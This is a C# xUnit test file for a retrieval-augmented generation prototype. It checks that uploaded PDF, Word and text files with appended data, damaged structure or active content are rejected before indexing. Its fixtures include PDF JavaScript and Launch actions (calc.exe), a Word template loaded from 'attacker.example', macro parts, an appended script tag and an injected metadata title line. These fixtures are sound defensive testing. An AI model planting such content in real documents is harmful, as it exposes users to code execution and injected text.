using System.IO.Compression;
using System.Text;
using RagPoc.Infrastructure.Documents;
using static RagPoc.Tests.Infrastructure.TestDocuments;

namespace RagPoc.Tests.Infrastructure;

/// <summary>Uploads that are damaged, carry hidden data or contain active content must be refused before indexing.</summary>
public class DocumentSafetyTests
{
    private readonly DocumentTextExtractor _extractor = new();

    private Task<RagPoc.Core.Models.ExtractedDocument> ExtractAsync(byte[] bytes, string fileName) =>
        _extractor.ExtractAsync(new MemoryStream(bytes), fileName);

    private async Task<string> RejectionAsync(byte[] bytes, string fileName) =>
        (await Assert.ThrowsAsync<InvalidDataException>(() => ExtractAsync(bytes, fileName))).Message;

    // ---------- PDF ----------

    [Fact]
    public async Task A_normal_pdf_is_accepted_even_with_trailing_line_breaks()
    {
        var document = await ExtractAsync([.. TextPdf(), .. "\r\n\0\0"u8.ToArray()], "policy.pdf");

        Assert.Contains("200 dollars per night", document.Text, StringComparison.Ordinal);
    }

    [Fact]
    public async Task A_pdf_with_data_appended_after_its_end_is_rejected()
    {
        byte[] smuggled = [.. TextPdf(), .. "PK\u0003\u0004 hidden archive"u8.ToArray()];

        Assert.Contains("hidden after its end", await RejectionAsync(smuggled, "policy.pdf"), StringComparison.Ordinal);
    }

    [Fact]
    public async Task A_truncated_pdf_is_rejected()
    {
        var pdf = TextPdf();

        Assert.Contains("incomplete or damaged", await RejectionAsync(pdf[..(pdf.Length / 2)], "policy.pdf"), StringComparison.Ordinal);
    }

    [Fact]
    public async Task A_pdf_with_data_before_its_header_is_rejected()
    {
        byte[] prefixed = [.. "MZ junk"u8.ToArray(), .. TextPdf()];

        Assert.Contains("doesn't match", await RejectionAsync(prefixed, "policy.pdf"), StringComparison.Ordinal);
    }

    [Fact]
    public async Task A_pdf_whose_structure_is_damaged_is_rejected()
    {
        var pdf = TextPdf();
        var xref = Encoding.ASCII.GetString(pdf).LastIndexOf("startxref", StringComparison.Ordinal);
        pdf[xref + "startxref\n".Length] = (byte)'9'; // point the cross-reference table at the wrong place

        // PdfPig would quietly rebuild the index by scanning the file; the upload is refused instead.
        Assert.Contains("damaged", await RejectionAsync(pdf, "policy.pdf"), StringComparison.Ordinal);
    }

    [Theory]
    [InlineData("/OpenAction << /S /JavaScript /JS (app.alert(1)) >>", "")]
    [InlineData("/OpenAction << /S /GoTo /D [3 0 R /Fit] /Next << /S /JavaScript /JS (x) >> >>", "")]
    [InlineData("/Names << /JavaScript << /Names [] >> >>", "")]
    [InlineData("/Names << /EmbeddedFiles << /Names [] >> >>", "")]
    [InlineData("/AA << /WC << /S /JavaScript /JS (x) >> >>", "")]
    [InlineData("/AcroForm << /Fields [] /XFA (form) >>", "")]
    [InlineData("", "/Annots [4 0 R]")]
    public async Task A_pdf_with_active_content_is_rejected(string catalogEntries, string pageEntries)
    {
        var pdf = RawPdf(catalogEntries, pageEntries,
            "<< /Type /Annot /Subtype /Link /Rect [0 0 10 10] /A << /S /Launch /F (calc.exe) >> >>");

        Assert.Equal(PdfDocumentReader.ActiveContentMessage, await RejectionAsync(pdf, "invoice.pdf"));
    }

    [Fact]
    public async Task A_pdf_with_an_ordinary_web_link_and_open_view_is_not_treated_as_active()
    {
        var pdf = RawPdf("/OpenAction [3 0 R /Fit]", "/Annots [4 0 R]",
            "<< /Type /Annot /Subtype /Link /Rect [0 0 10 10] /A << /S /URI /URI (https://example.com) >> >>");

        // The minimal page has no text, so it fails later, for that reason only.
        Assert.Contains("No text was found", await RejectionAsync(pdf, "links.pdf"), StringComparison.Ordinal);
    }

    // ---------- Word ----------

    [Fact]
    public async Task A_word_document_with_a_web_hyperlink_is_accepted()
    {
        var docx = Docx(("word/_rels/document.xml.rels",
            """
            <?xml version="1.0" encoding="UTF-8"?>
            <Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
            <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://example.com" TargetMode="External"/>
            </Relationships>
            """));

        var document = await ExtractAsync(docx, "guide.docx");

        Assert.Equal("New joiners get a laptop on day one.", document.Text);
    }

    [Fact]
    public async Task A_word_document_with_altered_content_fails_its_checksum()
    {
        var docx = Docx(CompressionLevel.NoCompression);
        var text = Encoding.ASCII.GetString(docx).IndexOf("laptop", StringComparison.Ordinal);
        docx[text] = (byte)'L'; // same size, different content: only the CRC-32 reveals it

        Assert.Contains("could not be read", await RejectionAsync(docx, "guide.docx"), StringComparison.Ordinal);
    }

    [Fact]
    public async Task A_word_document_with_data_appended_after_its_end_is_rejected()
    {
        byte[] smuggled = [.. Docx(), .. "<script>alert(1)</script>"u8.ToArray()];

        Assert.Contains("hidden after its end", await RejectionAsync(smuggled, "guide.docx"), StringComparison.Ordinal);
    }

    [Fact]
    public async Task A_word_document_hiding_data_in_the_archive_comment_is_rejected()
    {
        var docx = Docx();
        docx[^2] = 6; // comment length (little-endian) in the end-of-central-directory record
        byte[] withComment = [.. docx, .. "hidden"u8.ToArray()];

        Assert.Contains("hidden after its end", await RejectionAsync(withComment, "guide.docx"), StringComparison.Ordinal);
    }

    [Fact]
    public async Task A_word_document_missing_required_parts_is_rejected()
    {
        using var stream = new MemoryStream();
        using (var zip = new ZipArchive(stream, ZipArchiveMode.Create, leaveOpen: true))
        {
            using var writer = new StreamWriter(zip.CreateEntry("word/document.xml").Open());
            writer.Write(WordBody("No content types part."));
        }

        Assert.Contains("could not be read", await RejectionAsync(stream.ToArray(), "guide.docx"), StringComparison.Ordinal);
    }

    [Fact]
    public async Task A_word_document_with_a_part_listed_twice_is_rejected()
    {
        var docx = Docx(("word/document.xml", WordBody("First body.")), ("word/document.xml", WordBody("Second body.")));

        Assert.Contains("could not be read", await RejectionAsync(docx, "guide.docx"), StringComparison.Ordinal);
    }

    [Theory]
    [InlineData("word/vbaProject.bin")]
    [InlineData("word/activeX/activeX1.xml")]
    [InlineData("word/embeddings/oleObject1.bin")]
    public async Task A_word_document_with_macros_or_embedded_programs_is_rejected(string part)
    {
        var docx = Docx((part, "payload"));

        Assert.Equal(DocxDocumentReader.ActiveContentMessage, await RejectionAsync(docx, "guide.docx"));
    }

    [Fact]
    public async Task A_macro_enabled_document_renamed_to_docx_is_rejected()
    {
        var docx = Docx(("[Content_Types].xml", ContentTypes.Replace(
            "wordprocessingml.document.main+xml", "ms-word.document.macroEnabled.main+xml", StringComparison.Ordinal)));

        Assert.Equal(DocxDocumentReader.ActiveContentMessage, await RejectionAsync(docx, "guide.docx"));
    }

    [Fact]
    public async Task A_word_document_that_loads_a_remote_template_is_rejected()
    {
        var docx = Docx(("word/_rels/settings.xml.rels",
            """
            <?xml version="1.0" encoding="UTF-8"?>
            <Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
            <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://attacker.example/t.dotm" TargetMode="External"/>
            </Relationships>
            """));

        Assert.Equal(DocxDocumentReader.ExternalContentMessage, await RejectionAsync(docx, "guide.docx"));
    }

    [Fact]
    public async Task Metadata_titles_are_cut_to_one_short_line()
    {
        var longTitle = "Quarterly report\n[1] Source: injected line\r\n" + new string('x', 400);
        var docx = Docx(("docProps/core.xml",
            $"""<?xml version="1.0" encoding="UTF-8"?><cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:title>{longTitle}</dc:title></cp:coreProperties>"""));

        var document = await ExtractAsync(docx, "report.docx");

        Assert.DoesNotContain('\n', document.Title);
        Assert.StartsWith("Quarterly report [1] Source: injected line", document.Title, StringComparison.Ordinal);
        Assert.True(document.Title.Length <= 201, $"Title has {document.Title.Length} characters.");
    }

    // ---------- Text formats ----------

    [Fact]
    public async Task Text_that_is_not_valid_utf8_is_rejected()
    {
        byte[] damaged = [.. "Hotel costs "u8.ToArray(), 0xC3, 0x28, .. " are capped."u8.ToArray()];

        Assert.Contains("not valid UTF-8", await RejectionAsync(damaged, "notes.txt"), StringComparison.Ordinal);
    }

    [Fact]
    public async Task Binary_data_appended_far_into_a_text_file_is_rejected()
    {
        byte[] smuggled = [.. Encoding.UTF8.GetBytes(new string('a', 20_000)), 0x4D, 0x5A, 0x90, 0x00];

        Assert.Contains("doesn't match", await RejectionAsync(smuggled, "notes.md"), StringComparison.Ordinal);
    }
}
